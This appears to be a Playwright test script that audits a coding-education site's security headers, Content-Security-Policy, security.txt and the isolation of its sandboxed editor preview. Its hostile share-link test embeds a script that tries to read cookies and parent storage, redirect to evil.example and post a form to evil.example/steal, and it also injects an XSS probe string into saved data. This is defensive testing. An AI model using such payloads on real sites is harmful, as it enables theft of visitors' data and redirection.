// Security audit checks on the production build, served with the headers
// from vercel.json (see serve.mjs). Each check is one claim from
// docs/SECURITY-AUDIT.md.
const { chromium } = require('playwright');
const B = 'http://localhost:4173';

const CONTENT = ['/', '/html', '/javascript', '/ai', '/game-design', '/reference', '/reference/html/main', '/reference/security/xss', '/blog', '/blog/what-you-need-to-start-coding', '/blog/how-to-read-error-messages', '/blog/learn-to-code-20-minutes-a-day', '/nope-404'];
const EDITORS = ['/html/website', '/css/website', '/html/email', '/security/web', '/html/website/sandbox', '/security/web/nest'];

(async () => {
  const b = await chromium.launch({ executablePath: process.env.CHROMIUM_PATH || undefined });
  let failures = 0;
  const ok = (l, c, d = '') => { console.log(`${c ? 'ok  ' : 'FAIL'} ${l}${d ? ' -> ' + d : ''}`); if (!c) failures++; };
  const ctx = await b.newContext({ viewport: { width: 1366, height: 900 } });

  // ---------------------------------------------------------- headers
  const head = async (path) => (await ctx.request.get(B + path)).headers();
  let allBase = true;
  const missing = [];
  for (const path of [...CONTENT, ...EDITORS]) {
    const h = await head(path);
    const need = {
      'x-content-type-options': 'nosniff',
      'x-frame-options': 'DENY',
      'referrer-policy': 'strict-origin-when-cross-origin',
    };
    for (const [k, v] of Object.entries(need)) if (h[k] !== v) { allBase = false; missing.push(`${path} ${k}`); }
    if (!/camera=\(\)/.test(h['permissions-policy'] ?? '')) { allBase = false; missing.push(`${path} permissions-policy`); }
  }
  ok('every page sends nosniff, X-Frame-Options, Referrer-Policy and Permissions-Policy', allBase, missing.slice(0, 4).join(' | '));
  const strict = await Promise.all(CONTENT.map(async (p) => [p, (await head(p))['content-security-policy'] ?? '']));
  ok('content pages send the strict Content-Security-Policy', strict.every(([, c]) => /default-src 'self'/.test(c) && /script-src 'self'(;|$)/.test(c) && /frame-ancestors 'none'/.test(c) && /object-src 'none'/.test(c)), strict.filter(([, c]) => !c).map(([p]) => p).join(' '));
  ok('the strict policy allows no inline or eval script', strict.every(([, c]) => !/script-src[^;]*('unsafe-inline'|'unsafe-eval'|\*)/.test(c)));
  const editors = await Promise.all(EDITORS.map(async (p) => [p, (await head(p))['content-security-policy'] ?? '']));
  ok("editor pages forbid being framed (and nothing that would break the preview)", editors.every(([, c]) => c === "frame-ancestors 'none'"), editors.map(([, c]) => c).join(' | '));
  ok('static assets are cached for a year, immutable', /immutable/.test((await head('/' + (await (await ctx.request.get(B + '/')).text()).match(/\/assets\/[^"]+\.js/)[0].slice(1)))['cache-control'] ?? ''));

  // RFC 9116: a security.txt with a contact, a future expiry under a year, and its own address.
  const st = await ctx.request.get(B + '/.well-known/security.txt');
  const stText = await st.text();
  const expires = new Date((stText.match(/^Expires:\s*(.+)$/m) || [])[1] || 0);
  const daysLeft = (expires - Date.now()) / 864e5;
  ok('security.txt is served as UTF-8 text with a contact and a canonical address', st.status() === 200 && /text\/plain; charset=utf-8/.test(st.headers()['content-type'] || '') && /^Contact:\s*https:\/\//m.test(stText) && /^Canonical:\s*https:\/\/www\.tagsmiths\.com\/\.well-known\/security\.txt/m.test(stText));
  ok('security.txt has not expired and is renewed within a year', daysLeft > 30 && daysLeft < 366, `${Math.round(daysLeft)} days left`);

  // ------------------------------------------------- no inline script anywhere
  const sm = await (await ctx.request.get(B + '/sitemap.xml')).text();
  const locs = [...sm.matchAll(/<loc>https:\/\/www\.tagsmiths\.com([^<]*)<\/loc>/g)].map((m) => m[1] || '/');
  const inline = [];
  const handlers = [];
  for (const path of locs) {
    const html = await (await ctx.request.get(B + path)).text();
    for (const m of html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)) {
      if (!/\bsrc\s*=/.test(m[1]) && !/application\/ld\+json/.test(m[1])) inline.push(path);
    }
    if (/<[a-z][^>]*\son[a-z]+\s*=/i.test(html.slice(html.indexOf('<body')))) handlers.push(path);
  }
  ok(`none of the ${locs.length} pages in the sitemap has inline script code`, inline.length === 0, inline.slice(0, 3).join(' '));
  ok('none has an inline event handler (onclick=...)', handlers.length === 0, handlers.slice(0, 3).join(' '));

  // ------------------------------------------- the policy never blocks the site
  const violations = [];
  const requests = [];
  const p = await ctx.newPage();
  p.on('console', (m) => /Content Security Policy|Refused to/i.test(m.text()) && violations.push(`${p.url()}: ${m.text().slice(0, 140)}`));
  p.on('pageerror', (e) => violations.push(`${p.url()}: pageerror ${e.message}`));
  p.on('request', (r) => requests.push(r.url()));
  await p.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => (window.__csp = (window.__csp || []).concat(`${e.violatedDirective} ${e.blockedURI}`)));
  });
  const seen = async (path) => {
    await p.goto(B + path, { waitUntil: 'networkidle' });
    await p.waitForTimeout(250);
    const v = await p.evaluate(() => window.__csp || []);
    if (v.length) violations.push(`${path}: ${v.join(', ')}`);
  };
  for (const path of CONTENT) await seen(path);
  // Use the interactive parts, where a blocked script or frame would show.
  await p.goto(B + '/blog/what-you-need-to-start-coding', { waitUntil: 'networkidle' });
  await p.fill('#tryit-code', '<h1>csp check</h1>');
  await p.click('text=surprise me');
  for (const m of await p.$$('.myth')) await m.click();
  await p.waitForTimeout(400);
  const frame = p.frames().find((f) => f !== p.mainFrame());
  ok('the blog\'s live editor still draws its sandboxed page under the policy', !!frame && (await frame.evaluate(() => document.body.innerText.length)) > 0);
  await p.goto(B + '/ai', { waitUntil: 'networkidle' });
  await p.fill('#eliza-input', 'I feel fine'); await p.press('#eliza-input', 'Enter');
  await p.locator('.demo-perceptron button:has-text("learn")').click();
  await p.waitForTimeout(600);
  ok('ELIZA and the perceptron still run under the policy', /Do you often feel/.test(await p.textContent('.demo-eliza')));
  await p.goto(B + '/game-design', { waitUntil: 'networkidle' });
  await p.locator('.demo-gamefeel .gamefeel-canvas').click();
  await p.waitForTimeout(800);
  ok('the game feel lab still runs under the policy', (await p.textContent('.demo-gamefeel .demo-status')).length > 0);
  await p.goto(B + '/html/website', { waitUntil: 'networkidle' });
  await p.click('.cm-content');
  await p.keyboard.press('Control+A');
  await p.keyboard.insertText('<h1 id="x">editor ok</h1><script>document.getElementById("x").textContent="script ran"</script>');
  await p.waitForTimeout(900);
  const pf = p.frames().find((f) => f !== p.mainFrame());
  ok("a learner's own inline script still runs in the editor preview", !!pf && (await pf.evaluate(() => document.getElementById('x')?.textContent)) === 'script ran');
  for (const path of EDITORS) await seen(path);
  ok('no Content-Security-Policy violations on any page type', violations.length === 0, violations.slice(0, 3).join(' | '));

  // ---------------------------------------------- nothing is fetched from Google
  const external = [...new Set(requests.map((u) => new URL(u).hostname).filter((h) => h !== 'localhost' && !h.endsWith('.example')))]; // .example: the security lesson's fake addresses, which exist nowhere
  ok('visiting every page contacts no other host (no Google Fonts)', external.length === 0, external.join(', '));
  await p.goto(B + '/', { waitUntil: 'networkidle' });
  ok('the self-hosted fonts load', await p.evaluate(async () => { await document.fonts.ready; return document.fonts.check('800 16px Manrope') && document.fonts.check('400 14px "IBM Plex Mono"'); }));
  ok('the title font is Manrope, from our own files', (await p.evaluate(() => [...document.fonts].filter((f) => f.status === 'loaded').map((f) => f.family))).some((f) => /Manrope/.test(f)));

  // --------------------------------------------- a hostile share link, in the sandbox
  // This page is what a malicious person could send as a link. It tries
  // everything a script in the preview might do to the site around it.
  const hostile = `<h1>free pizza</h1><pre id="out"></pre><form id="f" action="https://evil.example/steal" method="post"><input name="x" value="1"></form>
<script>
  var out = [];
  function t(name, fn) { try { var r = fn(); out.push(name + ': LEAKED ' + String(r).slice(0, 40)); } catch (e) { out.push(name + ': blocked (' + e.name + ')'); } }
  t('parent storage', function () { return parent.localStorage.getItem('tagsmiths-theme'); });
  t('parent document', function () { return parent.document.title; });
  t('own storage', function () { return localStorage.length; });
  t('cookie', function () { return document.cookie; });
  t('top navigation', function () { top.location.href = 'https://evil.example/'; return 'navigated'; });
  t('parent navigation', function () { parent.location.assign('https://evil.example/'); return 'navigated'; });
  try { document.getElementById('f').submit(); out.push('form submit: called (the browser blocks it silently; see the network check)'); } catch (e) { out.push('form submit: blocked (' + e.name + ')'); }
  document.getElementById('out').textContent = out.join('\\n');
<\/script>`;
  const url = `${B}/html/website/sandbox#share=${Buffer.from(hostile).toString('base64url')}`;
  const popups = [];
  ctx.on('page', (pg) => popups.push(pg.url()));
  await p.goto(url, { waitUntil: 'networkidle' });
  await p.waitForTimeout(1200);
  const hf = p.frames().find((f) => f !== p.mainFrame());
  const report = hf ? await hf.evaluate(() => document.getElementById('out')?.textContent || '') : '';
  console.log(report.split('\n').map((l) => '       ' + l).join('\n'));
  ok('hostile share link: the script ran (so the test is real)', report.includes('parent storage'));
  ok('hostile share link: it cannot read the site\'s storage or page', /parent storage: blocked/.test(report) && /parent document: blocked/.test(report));
  ok('hostile share link: it has no storage or cookies of its own', /own storage: blocked/.test(report) && /cookie: blocked/.test(report));
  ok('hostile share link: it cannot send the visitor away', p.url().startsWith(B + '/html/website/sandbox') && !/evil\.example/.test(p.url()) && !requests.some((r) => /evil\.example/.test(r)));
  ok('hostile share link: its form cannot be submitted', !requests.some((r) => /evil\.example\/steal/.test(r)));
  ok('hostile share link: no new windows opened', popups.length === 0, popups.join(' '));
  ok('hostile share link: the visitor is told it is an unsaved copy', /unsaved|shared/i.test(await p.textContent('body')));
  ok('hostile share link: the visitor\'s own sandbox was not overwritten', (await p.evaluate(() => localStorage.getItem('tagsmiths-sandbox'))) === null || !(await p.evaluate(() => localStorage.getItem('tagsmiths-sandbox'))).includes('free pizza'));

  // -------------------------------------------- tampered saved data does not crash
  const garbage = ['{"x":', 'null', '7', '[]', '{}', '"text"', '[{"a":1}]', '<script>alert(1)</script>'];
  const keys = ['tagsmiths-assist', 'tagsmiths-blog-plan30', 'tagsmiths-code', 'tagsmiths-css-step', 'tagsmiths-key-size', 'tagsmiths-my-projects', 'tagsmiths-puzzles-solved', 'tagsmiths-sandbox', 'tagsmiths-security-step', 'tagsmiths-sound', 'tagsmiths-step-v3', 'tagsmiths-theme', 'tagsmiths-gamefeel-best'];
  const crashes = [];
  for (const g of garbage) {
    const c2 = await b.newContext({ viewport: { width: 1366, height: 900 } });
    await c2.addInitScript(([ks, val]) => { try { for (const k of ks) localStorage.setItem(k, val); } catch {} }, [keys, g]);
    const q = await c2.newPage();
    const errs = [];
    q.on('pageerror', (e) => errs.push(e.message));
    for (const path of ['/', '/html/website', '/html/website/myprojects', '/html/website/solve', '/html/website/sandbox', '/security/web', '/blog/learn-to-code-20-minutes-a-day', '/ai#language-models', '/game-design']) {
      await q.goto(B + path, { waitUntil: 'networkidle' });
      await q.waitForTimeout(150);
      const blank = await q.evaluate(() => (document.body.innerText || '').trim().length < 20);
      if (blank) errs.push(`${path} rendered blank`);
    }
    if (errs.length) crashes.push(`${JSON.stringify(g).slice(0, 18)} -> ${errs[0].slice(0, 80)}`);
    await c2.close();
  }
  ok('mangled saved data (8 shapes in 13 keys) never crashes or blanks a page', crashes.length === 0, crashes.slice(0, 3).join(' | '));

  console.log(failures ? `\n${failures} FAILURES` : '\nALL AUDIT CHECKS PASSED');
  await b.close();
  process.exit(failures ? 1 : 0);
})();
